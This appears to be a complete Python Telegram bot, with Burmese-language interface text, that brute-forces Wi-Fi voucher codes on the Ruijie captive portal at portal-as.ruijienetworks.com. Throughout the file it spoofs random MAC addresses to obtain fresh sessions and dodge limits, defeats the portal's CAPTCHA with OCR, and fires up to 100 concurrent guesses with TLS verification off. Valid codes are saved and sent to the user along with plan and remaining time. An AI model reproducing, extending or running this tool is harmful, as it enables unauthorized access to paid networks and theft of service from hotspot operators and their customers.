#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# ==============================================
#  Ruijie Voucher Scanner Bot (VPS / Hits Only)
# ==============================================

import asyncio
import json
import logging
import os
import random
import re
import string
import time
import uuid
import aiohttp
from aiohttp import web
from telebot.async_telebot import AsyncTeleBot
from telebot.types import InlineKeyboardButton, InlineKeyboardMarkup

logging.basicConfig(
    level=logging.WARNING,
    format="%(asctime)s - %(levelname)s - %(message)s",
)

try:
    import cv2
    import ddddocr
    import numpy as np
    _HAS_OCR = True
except ImportError:
    _HAS_OCR = False

# VPS ပေါ်တွင် export BOT_TOKEN="YOUR_TOKEN" ဖြင့် ထည့်သုံးပါ (သို့မဟုတ် အောက်တွင် တိုက်ရိုက်ထည့်ပါ)
BOT_TOKEN = os.environ.get("BOT_TOKEN", "YOUR_TELEGRAM_BOT_TOKEN").strip()
ADMIN_ID = os.environ.get("ADMIN_ID", "").strip()  # သတ်မှတ်ထားသော ID ပဲ သုံးစေချင်ရင် ထည့်ပါ (မထည့်ရင် အားလုံးသုံးနိုင်သည်)

CONCURRENCY = int(os.environ.get("CONCURRENCY", 100))
BATCH_SIZE = int(os.environ.get("BATCH_SIZE", 200))
DEFAULT_START_DIGIT = "3"
RESULT_FILE = "result.json"

bot = AsyncTeleBot(BOT_TOKEN)
user_sessions = {}
scan_tasks = {}
_connector = None
_ocr = None
_voucher_sem = None
_result_lock = asyncio.Lock()


def is_authorized(chat_id):
    if not ADMIN_ID:
        return True
    return str(chat_id) == str(ADMIN_ID)


async def load_results():
    async with _result_lock:
        if os.path.exists(RESULT_FILE):
            try:
                with open(RESULT_FILE, "r", encoding="utf-8") as f:
                    data = json.load(f)
                    return data if isinstance(data, dict) else {}
            except Exception:
                return {}
        return {}


async def save_hit_result(chat_id, hit_entry):
    async with _result_lock:
        results = {}
        if os.path.exists(RESULT_FILE):
            try:
                with open(RESULT_FILE, "r", encoding="utf-8") as f:
                    loaded = json.load(f)
                    if isinstance(loaded, dict):
                        results = loaded
            except Exception:
                results = {}

        cid = str(chat_id)
        if cid not in results:
            results[cid] = []
        if hit_entry not in results[cid]:
            results[cid].append(hit_entry)
            try:
                with open(RESULT_FILE, "w", encoding="utf-8") as f:
                    json.dump(results, f, ensure_ascii=False, indent=4)
            except Exception as e:
                print(f"Error saving results: {e}", flush=True)


async def handle_health(request):
    return web.Response(text="Ruijie Voucher Scanner Bot is running.")


async def web_server():
    app = web.Application()
    app.router.add_get("/", handle_health)
    runner = web.AppRunner(app)
    await runner.setup()
    port = int(os.environ.get("PORT", 8099))
    site = web.TCPSite(runner, "0.0.0.0", port)
    await site.start()


def _init_ocr():
    global _ocr
    if _ocr is None and _HAS_OCR:
        try:
            _ocr = ddddocr.DdddOcr(show_ad=False)
        except Exception:
            _ocr = None
    return _ocr


def _ocr_sync(image_bytes):
    ocr = _init_ocr()
    if ocr is None:
        return None
    try:
        nparr = np.frombuffer(image_bytes, np.uint8)
        img = cv2.imdecode(nparr, cv2.IMREAD_COLOR)
        if img is None:
            return None
        gray = cv2.cvtColor(img, cv2.COLOR_BGR2GRAY)
        blur = cv2.GaussianBlur(gray, (3, 3), 0)
        _, th = cv2.threshold(blur, 0, 255, cv2.THRESH_BINARY + cv2.THRESH_OTSU)
        _, buf = cv2.imencode(".png", th)
        return ocr.classification(buf.tobytes()).upper()
    except Exception:
        return None


async def captcha_text(image_bytes):
    return await asyncio.to_thread(_ocr_sync, image_bytes)


async def captcha_image(client_session, session_id):
    headers = {
        "authority": "portal-as.ruijienetworks.com",
        "accept": "image/avif,image/webp,image/apng,image/svg+xml,image/*,*/*;q=0.8",
        "user-agent": "Mozilla/5.0 (Linux; Android 12; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36",
    }
    try:
        async with client_session.get(
            "https://portal-as.ruijienetworks.com/api/auth/captcha/image",
            params={"sessionId": session_id, "_t": str(time.time())},
            headers=headers,
            timeout=aiohttp.ClientTimeout(total=4),
            ssl=False,
        ) as r:
            if r.status == 200:
                return await r.read()
    except Exception:
        pass
    return None


async def verify_captcha(client_session, session_id, text):
    headers = {
        "authority": "portal-as.ruijienetworks.com",
        "content-type": "application/json",
        "user-agent": "Mozilla/5.0 (Linux; Android 12; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36",
    }
    try:
        async with client_session.post(
            "https://portal-as.ruijienetworks.com/api/auth/captcha/verify",
            headers=headers,
            json={"sessionId": session_id, "authCode": text},
            timeout=aiohttp.ClientTimeout(total=4),
            ssl=False,
        ) as r:
            if r.status == 200:
                d = await r.json()
                if d.get("success") is True:
                    return session_id
    except Exception:
        pass
    return None


def get_mac():
    b = random.choice([0x02, 0x06, 0x0A, 0x0E])
    return ":".join(f"{x:02x}" for x in ([b] + [random.randint(0, 255) for _ in range(5)]))


def replace_mac(url, new_mac):
    if re.search(r"(?<=[?&]mac=)[^&]+", url):
        return re.sub(r"(?<=[?&]mac=)[^&]+", new_mac, url)
    sep = "&" if "?" in url else "?"
    return f"{url}{sep}mac={new_mac}"


async def get_session_id(client_session, session_url, previous_session_id=None):
    mac = get_mac()
    url = replace_mac(session_url, mac)
    headers = {
        "user-agent": "Mozilla/5.0 (Linux; Android 12; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36"
    }
    try:
        async with client_session.get(
            url,
            headers=headers,
            allow_redirects=True,
            timeout=aiohttp.ClientTimeout(total=4),
            ssl=False,
        ) as req:
            response = str(req.url)
            session_id = re.search(r"[?&]sessionId=([a-zA-Z0-9]+)", response)
            if session_id:
                return session_id.group(1)
    except Exception:
        pass
    return previous_session_id


def iter_codes(mode, start_digit=DEFAULT_START_DIGIT):
    mode = str(mode)
    prefix = str(start_digit).strip()
    if prefix not in string.digits or len(prefix) != 1:
        raise ValueError(f"မှားယွင်းသော အစဂဏန်း (0-9 ဖြစ်ရမည်): {start_digit}")

    if mode in ["6", "7"]:
        length = int(mode)
        codes = [str(i).zfill(length) for i in range(10 ** length)]
        random.shuffle(codes)
        yield from codes
    elif mode == "8":
        while True:
            yield "".join(random.choice(string.digits) for _ in range(8))
    elif mode == "9":
        while True:
            yield prefix + "".join(random.choice(string.digits) for _ in range(8))
    elif mode.startswith("alpha_"):
        length = int(mode.split("_")[1])
        while True:
            yield "".join(random.choice(string.ascii_lowercase) for _ in range(length))
    elif mode.startswith("mixed_"):
        length = int(mode.split("_")[1])
        chars = string.ascii_lowercase + string.digits
        while True:
            yield "".join(random.choice(chars) for _ in range(length))
    elif mode == "random":
        while True:
            yield "".join(random.choice(string.digits) for _ in range(8))
    else:
        raise ValueError(f"မှားယွင်းသော Mode: {mode}")


async def code_expires_date(session_id):
    h_macc2 = {
        "authority": "portal-as.ruijienetworks.com",
        "accept": "application/json, */*; q=0.01",
        "user-agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36",
    }
    h_auth = {
        "authority": "portal-as.ruijienetworks.com",
        "accept": "application/json, text/javascript, */*; q=0.01",
        "accept-language": "en-US,en;q=0.9",
        "content-type": "application/json;",
        "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/148.0.0.0 Safari/537.36 Edg/148.0.0.0",
        "x-requested-with": "XMLHttpRequest",
    }

    endpoints = [
        (f"https://portal-as.ruijienetworks.com/api/auth/balance/getBalance/{session_id}", h_auth),
        (f"https://portal-as.ruijienetworks.com/api/macc2/balance/getBalance/{session_id}", h_macc2),
    ]

    for url, headers in endpoints:
        try:
            async with aiohttp.ClientSession(
                connector=_connector,
                connector_owner=False,
                timeout=aiohttp.ClientTimeout(total=15),
            ) as s:
                async with s.get(url, headers=headers, ssl=False) as r:
                    data = await r.json()
                    res = data.get("result") or data.get("data") or {}

                    plan = res.get("profileName") or res.get("planName") or "Unknown"

                    remaining = res.get("remainingMinutes")
                    if remaining is not None:
                        remaining = int(remaining)
                        if remaining >= 0:
                            hh, mm = divmod(remaining, 60)
                            time_str = f"{hh}h {mm}m" if hh else f"{mm}m"
                        else:
                            time_str = f"Expired ({remaining} mins)"
                        return plan, time_str

                    total = res.get("totalMinutes") or res.get("totalTime")
                    if total is not None:
                        try:
                            hh, mm = divmod(int(total), 60)
                            time_str = f"{hh}h {mm}m" if hh else f"{mm}m"
                            return plan, time_str
                        except Exception:
                            pass
        except Exception:
            continue

    return "Unknown", "Unknown"


async def perform_check(session_url, code, chat_id, scan_id):
    current_task = scan_tasks.get(chat_id)
    if not current_task or current_task.get("scan_id") != scan_id or current_task.get("stop"):
        return False, "stopped"

    post_url = "https://portal-as.ruijienetworks.com/api/auth/voucher/?lang=en_US"
    timeout = aiohttp.ClientTimeout(total=5)
    async with aiohttp.ClientSession(
        connector=_connector,
        connector_owner=False,
        timeout=timeout,
    ) as task_session:
        session_id = await get_session_id(task_session, session_url, None)
        if not session_id:
            return False, "retry"

        auth_code = None
        if _HAS_OCR:
            for _ in range(2):
                try:
                    image = await captcha_image(task_session, session_id)
                    if not image:
                        continue
                    text = await captcha_text(image)
                    if not text:
                        continue
                    verified = await verify_captcha(task_session, session_id, text)
                    if verified:
                        auth_code = text
                        break
                except Exception:
                    pass
            if not auth_code:
                return False, "retry"

        data = {
            "accessCode": code,
            "sessionId": session_id,
            "apiVersion": 1,
            "authCode": auth_code or "",
        }
        headers = {
            "content-type": "application/json",
            "user-agent": "Mozilla/5.0 (Linux; Android 12; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36",
        }
        try:
            async with task_session.post(post_url, json=data, headers=headers, ssl=False) as req:
                response = await req.text()
        except Exception:
            return False, "retry"

    if not response:
        return False, "retry"

    if "logonUrl" in response or "STA" in response:
        plan_name, plan_time = await code_expires_date(session_id)
        hit_entry = f"💎 {code} | Plan: {plan_name} | Time: {plan_time}"
        await save_hit_result(chat_id, hit_entry)
        print(f"FOUND [{chat_id}] -> {hit_entry}", flush=True)

        if chat_id in user_sessions:
            user_sessions[chat_id].setdefault("hit_codes", []).append(hit_entry)

        try:
            markup = InlineKeyboardMarkup()
            markup.add(InlineKeyboardButton("🛑 စကန်ရပ်ရန်", callback_data="stop_scan"))
            await bot.send_message(
                chat_id,
                f"⚔️ <b>ကုဒ်အမှန် တွေ့ရှိပါပြီ!</b>\n"
                f"💎 <b>ကုဒ်:</b> <code>{code}</code>\n"
                f"🃏 <b>Plan:</b> {plan_name}\n"
                f"⏰ <b>Time:</b> {plan_time}",
                parse_mode="HTML",
                reply_markup=markup,
            )
        except Exception:
            pass
        return True, "found"

    if any(x in response for x in ["limit", "Limited"]):
        return False, "limited"
    return False, "checked"


async def run_bruteforce(mode, chat_id, session_url, scan_id, start_digit=DEFAULT_START_DIGIT):
    global _voucher_sem
    _init_ocr()
    if _voucher_sem is None:
        _voucher_sem = asyncio.Semaphore(CONCURRENCY)

    try:
        code_iter = iter_codes(mode, start_digit=start_digit)
    except Exception as e:
        await bot.send_message(chat_id, f"⚠️ အမှားအယွင်း: {e}")
        return

    user_sessions.setdefault(chat_id, {})["hit_codes"] = []

    try:
        while True:
            current_task = scan_tasks.get(chat_id)
            if not current_task or current_task.get("scan_id") != scan_id or current_task.get("stop"):
                break

            batch = []
            for _ in range(BATCH_SIZE):
                try:
                    batch.append(next(code_iter))
                except StopIteration:
                    break
            if not batch:
                break

            async def _check(c):
                async with _voucher_sem:
                    t = scan_tasks.get(chat_id)
                    if t and not t.get("stop"):
                        return await perform_check(session_url, c, chat_id, scan_id)
                return False, "stopped"

            await asyncio.gather(*[_check(c) for c in batch], return_exceptions=True)
            await asyncio.sleep(0.2)

        hit_list = user_sessions.get(chat_id, {}).get("hit_codes", [])
        summary = f"🏁 <b>စကန်ဖတ်ခြင်း ရပ်တန့်/ပြီးဆုံးပါပြီ</b> (တွေ့ရှိမှု: {len(hit_list)})"
        if hit_list:
            summary += "\n\n" + "\n".join(hit_list[-20:])

        markup = InlineKeyboardMarkup()
        markup.add(
            InlineKeyboardButton("🚀 ပင်မမီနူးသို့", callback_data="main_menu"),
            InlineKeyboardButton("📊 ရလဒ်များကြည့်ရန်", callback_data="cmd_result"),
        )
        await bot.send_message(chat_id, summary, parse_mode="HTML", reply_markup=markup)
    except asyncio.CancelledError:
        pass
    finally:
        scan_tasks.pop(chat_id, None)


def build_main_menu():
    markup = InlineKeyboardMarkup(row_width=2)
    markup.add(
        InlineKeyboardButton("🔗 URL ထည့်ရန်/ပြောင်းရန်", callback_data="update_url"),
        InlineKeyboardButton("🔢 ဂဏန်း ၉ လုံး (0-9 ရွေးရန်)", callback_data="select_mode_9"),
        InlineKeyboardButton("🔢 ဂဏန်း ၈ လုံး", callback_data="select_mode_8"),
        InlineKeyboardButton("🔢 ဂဏန်း ၇ လုံး", callback_data="select_mode_7"),
        InlineKeyboardButton("🔢 ဂဏန်း ၆ လုံး", callback_data="select_mode_6"),
        InlineKeyboardButton("📈 အခြေအနေ", callback_data="cmd_status"),
        InlineKeyboardButton("📊 ရလဒ်များ", callback_data="cmd_result"),
        InlineKeyboardButton("🛑 ရပ်တန့်ရန်", callback_data="cmd_stop"),
    )
    return markup


def build_digit_menu():
    markup = InlineKeyboardMarkup(row_width=5)
    digit_buttons = [
        InlineKeyboardButton(str(d), callback_data=f"select_digit_{d}") for d in range(10)
    ]
    markup.add(*digit_buttons)
    markup.add(InlineKeyboardButton("🔙 ပင်မမီနူးသို့", callback_data="main_menu"))
    return markup


@bot.message_handler(commands=["start"])
async def cmd_start(message):
    chat_id = message.chat.id
    if not is_authorized(chat_id):
        await bot.reply_to(message, "⛔ ခွင့်ပြုချက် မရှိပါ။")
        return

    session_data = user_sessions.setdefault(
        chat_id, {"url": None, "mode": "9", "start_digit": DEFAULT_START_DIGIT, "state": None}
    )
    session_data["state"] = None

    url_status = "✅ ထည့်သွင်းပြီး" if session_data.get("url") else "❌ မရှိသေးပါ"
    text = (
        "🌐 <b>Ruijie Voucher Scanner (Hits Only)</b>\n\n"
        f"🔗 <b>Session URL:</b> {url_status}\n"
        f"🎯 <b>လက်ရှိ Mode:</b> <code>{session_data.get('mode', '9')}</code>"
        + (
            f" (အစဂဏန်း: <code>{session_data.get('start_digit', DEFAULT_START_DIGIT)}</code>)"
            if session_data.get("mode") == "9"
            else ""
        )
        + "\n\n"
        "💡 <i>စကန်ဖတ်နေစဉ် ကြားဖြတ်စာများ မပြဘဲ ကုဒ်အမှန် (FOUND) တွေ့မှသာ ပေးပို့ပါမည်။</i>"
    )
    await bot.send_message(chat_id, text, parse_mode="HTML", reply_markup=build_main_menu())


@bot.message_handler(
    func=lambda message: user_sessions.get(message.chat.id, {}).get("state") == "awaiting_url"
)
async def handle_url_input(message):
    chat_id = message.chat.id
    if not is_authorized(chat_id):
        return

    url = (message.text or "").strip()
    if url.startswith("http"):
        user_sessions.setdefault(chat_id, {})["url"] = url
        user_sessions[chat_id]["state"] = None
        await bot.reply_to(message, "✅ <b>Session URL ကို သိမ်းဆည်းပြီးပါပြီ!</b>", parse_mode="HTML")
        await cmd_start(message)
    else:
        await bot.reply_to(
            message,
            "⚠️ <b>URL မှားယွင်းနေပါသည်။</b> http:// သို့မဟုတ် https:// ဖြင့်စသော URL ကို ပေးပို့ပါ။",
            parse_mode="HTML",
        )


@bot.callback_query_handler(func=lambda call: True)
async def callback_query(call):
    chat_id = call.message.chat.id
    if not is_authorized(chat_id):
        await bot.answer_callback_query(call.id, "Unauthorized", show_alert=True)
        return

    data = call.data
    await bot.answer_callback_query(call.id)
    user_sessions.setdefault(
        chat_id, {"url": None, "mode": "9", "start_digit": DEFAULT_START_DIGIT, "state": None}
    )

    if data == "main_menu":
        user_sessions[chat_id]["state"] = None
        await cmd_start(call.message)

    elif data == "update_url":
        user_sessions[chat_id]["state"] = "awaiting_url"
        await bot.send_message(
            chat_id,
            "🔗 <b>ကျေးဇူးပြု၍ သင်၏ Session URL ကို ပေးပို့ပါ:</b>",
            parse_mode="HTML",
        )

    elif data == "select_mode_9":
        user_sessions[chat_id]["mode"] = "9"
        user_sessions[chat_id]["state"] = None
        await bot.edit_message_text(
            chat_id=chat_id,
            message_id=call.message.message_id,
            text="🔢 <b>ဂဏန်း ၉ လုံးအတွက် အစဂဏန်း (0 မှ 9) ကို ရွေးချယ်ပါ:</b>",
            parse_mode="HTML",
            reply_markup=build_digit_menu(),
        )

    elif data.startswith("select_digit_"):
        digit = data.replace("select_digit_", "")
        if digit in string.digits and len(digit) == 1:
            user_sessions[chat_id]["mode"] = "9"
            user_sessions[chat_id]["start_digit"] = digit
            markup = InlineKeyboardMarkup()
            markup.add(InlineKeyboardButton("🚀 စကန်စတင်ရန် (Start Scan)", callback_data="start_scan_now"))
            markup.add(InlineKeyboardButton("🔢 အစဂဏန်း ပြန်ရွေးရန်", callback_data="select_mode_9"))
            markup.add(InlineKeyboardButton("🔙 ပင်မမီနူးသို့", callback_data="main_menu"))
            await bot.edit_message_text(
                chat_id=chat_id,
                message_id=call.message.message_id,
                text=(
                    f"🎯 <b>Mode:</b> ဂဏန်း ၉ လုံး (<code>{digit}XXXXXXXX</code>)\n\n"
                    "စကန်ဖတ်ခြင်း စတင်ရန် အောက်ပါခလုတ်ကို နှိပ်ပါ။"
                ),
                parse_mode="HTML",
                reply_markup=markup,
            )

    elif data.startswith("select_mode_"):
        mode = data.replace("select_mode_", "")
        user_sessions[chat_id]["mode"] = mode
        user_sessions[chat_id]["state"] = None
        markup = InlineKeyboardMarkup()
        markup.add(InlineKeyboardButton("🚀 စကန်စတင်ရန် (Start Scan)", callback_data="start_scan_now"))
        markup.add(InlineKeyboardButton("🔙 ပင်မမီနူးသို့", callback_data="main_menu"))
        await bot.edit_message_text(
            chat_id=chat_id,
            message_id=call.message.message_id,
            text=f"🎯 <b>ရွေးချယ်ထားသော Mode:</b> <code>{mode}</code>\n\nစကန်ဖတ်ခြင်း စတင်ရန် အောက်ပါခလုတ်ကို နှိပ်ပါ။",
            parse_mode="HTML",
            reply_markup=markup,
        )

    elif data == "start_scan_now":
        session_url = user_sessions[chat_id].get("url")
        if not session_url:
            await bot.send_message(
                chat_id,
                "⚠️ <b>Session URL မရှိသေးပါ။</b> အရင်ဆုံး 'URL ထည့်ရန်/ပြောင်းရန်' ကို နှိပ်ပါ။",
                parse_mode="HTML",
            )
            return

        if chat_id in scan_tasks and not scan_tasks[chat_id]["task"].done():
            await bot.send_message(chat_id, "⚠️ စကန်ဖတ်ခြင်း လက်ရှိ လုပ်ဆောင်ဆဲ ဖြစ်ပါသည်။")
            return

        mode = user_sessions[chat_id].get("mode", "9")
        start_digit = user_sessions[chat_id].get("start_digit", DEFAULT_START_DIGIT)
        scan_id = str(uuid.uuid4())

        markup = InlineKeyboardMarkup()
        markup.add(InlineKeyboardButton("🛑 စကန်ရပ်ရန်", callback_data="stop_scan"))

        mode_label = f"9 ({start_digit}XXXXXXXX)" if mode == "9" else mode
        await bot.send_message(
            chat_id,
            f"🚀 <b>စကန်ဖတ်ခြင်း စတင်နေပါပြီ...</b>\n"
            f"🎯 <b>Mode:</b> <code>{mode_label}</code>\n"
            f"🔕 <i>ကုဒ်အမှန် (FOUND) တွေ့ရှိမှသာ အကြောင်းကြားပါမည်။</i>",
            parse_mode="HTML",
            reply_markup=markup,
        )
        task = asyncio.create_task(
            run_bruteforce(mode, chat_id, session_url, scan_id, start_digit=start_digit)
        )
        scan_tasks[chat_id] = {"task": task, "stop": False, "scan_id": scan_id}

    elif data in ("stop_scan", "cmd_stop"):
        if chat_id in scan_tasks:
            scan_tasks[chat_id]["stop"] = True
            scan_tasks[chat_id]["task"].cancel()
            scan_tasks.pop(chat_id, None)
        await bot.send_message(chat_id, "🛑 <b>စကန်ဖတ်ခြင်းကို ရပ်တန့်လိုက်ပါပြီ။</b>", parse_mode="HTML")

    elif data == "cmd_status":
        if chat_id in scan_tasks and not scan_tasks[chat_id]["task"].done():
            mode = user_sessions[chat_id].get("mode", "9")
            start_digit = user_sessions[chat_id].get("start_digit", DEFAULT_START_DIGIT)
            detail = f"9 ({start_digit}XXXXXXXX)" if mode == "9" else mode
            await bot.send_message(
                chat_id,
                f"⚡ <b>စကန်ဖတ်နေဆဲ ဖြစ်ပါသည်</b> (Mode: <code>{detail}</code>)",
                parse_mode="HTML",
            )
        else:
            await bot.send_message(chat_id, "💤 လက်ရှိ စကန်ဖတ်နေခြင်း မရှိပါ။", parse_mode="HTML")

    elif data == "cmd_result":
        results = await load_results()
        codes = results.get(str(chat_id), [])
        if not codes:
            await bot.send_message(chat_id, "📭 တွေ့ရှိထားသော ကုဒ်အမှန် မရှိသေးပါ။", parse_mode="HTML")
        else:
            text = "🧾 <b>တွေ့ရှိထားသော ကုဒ်များ:</b>\n\n" + "\n".join(codes[-20:])
            await bot.send_message(chat_id, text, parse_mode="HTML")


async def main():
    global _connector
    if not BOT_TOKEN or BOT_TOKEN == "YOUR_TELEGRAM_BOT_TOKEN":
        raise RuntimeError("BOT_TOKEN မထည့်ရသေးပါ။ export BOT_TOKEN='...' ဖြင့် သတ်မှတ်ပေးပါ။")

    print("Telegram Scanner Bot started (Hits Only mode)...", flush=True)
    _connector = aiohttp.TCPConnector(limit=CONCURRENCY, ssl=False)
    asyncio.create_task(web_server())
    try:
        await bot.infinity_polling(skip_pending=True)
    finally:
        await _connector.close()


if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        pass